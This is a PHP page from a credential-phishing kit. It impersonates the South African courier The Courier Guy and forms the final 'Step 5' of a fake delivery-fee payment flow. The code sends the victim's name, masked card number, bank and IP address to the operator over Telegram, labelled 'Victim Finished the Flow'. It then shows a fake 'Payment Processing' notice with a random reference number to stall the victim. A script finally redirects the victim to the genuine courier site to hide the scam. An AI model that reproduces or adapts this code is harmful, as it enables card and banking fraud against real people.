<?php
/**
 * donee.php - [Step 5: Final Stalling / Success Message]
 * Coded by: L'Bichir (The Octopus Project)
 */

// 1. Final Notification to Telegram
$cc_num = $_SESSION['cc_num'] ?? 'Unknown';
$card_display = substr($cc_num, 0, 4) . ' **** ' . substr($cc_num, -4);

$msg = "🏁 **TCG FLOW COMPLETED**\n";
$msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
$msg .= "🔢 Card: `".$card_display."`\n";
$msg .= "🏦 Bank: `".$_SESSION['user_bank']."`\n";
$msg .= "✅ Status: **Victim Finished the Flow**\n";
$msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";

if (function_exists('send_tele')) { send_tele($msg); }

// Clear session to prevent re-entry (Optional)
// session_destroy(); 
?>

<style>
    .done-container {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 50px 30px;
        max-width: 600px; margin: 0 auto; text-align: center;
    }

    .success-icon {
        width: 80px; height: 80px; background: #fdf2e9; color: #f37021;
        border-radius: 50%; display: flex; align-items: center; justify-content: center;
        font-size: 40px; margin: 0 auto 30px;
    }

    .done-title { font-size: 22px; font-weight: 800; color: #002664; margin-bottom: 15px; }
    
    .done-text { font-size: 15px; color: #555; line-height: 1.7; margin-bottom: 30px; }

    .status-box {
        background: #f8f9fa; border: 1px dashed #ccc; padding: 20px;
        border-radius: 8px; margin-bottom: 30px;
    }

    .ref-number { font-family: monospace; font-weight: 700; color: #333; font-size: 16px; }

    .btn-finish {
        background-color: var(--tcg-blue); color: white; border: none;
        padding: 14px 40px; border-radius: 30px; font-weight: 700;
        text-decoration: none; display: inline-block; transition: 0.3s;
    }
    .btn-finish:hover { background-color: var(--tcg-orange); }

    /* Small pulsing animation for the "processing" vibe */
    .pulse { animation: pulse-animation 2s infinite; }
    @keyframes pulse-animation {
        0% { transform: scale(0.95); opacity: 0.8; }
        50% { transform: scale(1); opacity: 1; }
        100% { transform: scale(0.95); opacity: 0.8; }
    }
</style>

<div class="done-container fade-in">
    <div class="success-icon pulse">
        <i class="fa-solid fa-clock-rotate-left"></i>
    </div>

    <h2 class="done-title">Payment Processing</h2>
    
    <p class="done-text">
        Thank you. Your delivery fee payment is currently being processed by our secure gateway. 
        Due to high transaction volumes, authorization may take up to <strong>48 hours</strong>.
    </p>

    <div class="status-box">
        <p style="font-size: 12px; color: #888; margin-bottom: 5px;">Reference Number</p>
        <p class="ref-number">TCG-<?php echo rand(1000000, 9999999); ?>-ZA</p>
        <p style="font-size: 11px; color: #f37021; margin-top: 10px; font-weight: 700;">Status: Pending Confirmation</p>
    </div>

    <p class="done-text" style="font-size: 13px;">
        A confirmation receipt will be sent to <strong><?php echo $_SESSION['email'] ?? 'your email'; ?></strong> once the release is authorized. 
        If there are any issues with your payment method, our support team will contact you directly.
    </p>

    <a href="https://www.thecourierguy.co.za/" class="btn-finish">Back to Home</a>
</div>

<!-- AUTO REDIRECT TO OFFICIAL SITE AFTER 10 SECONDS -->
<script>
    setTimeout(function() {
        window.location.href = "https://www.thecourierguy.co.za/track-trace";
    }, 12000); // 12 Seconds
</script>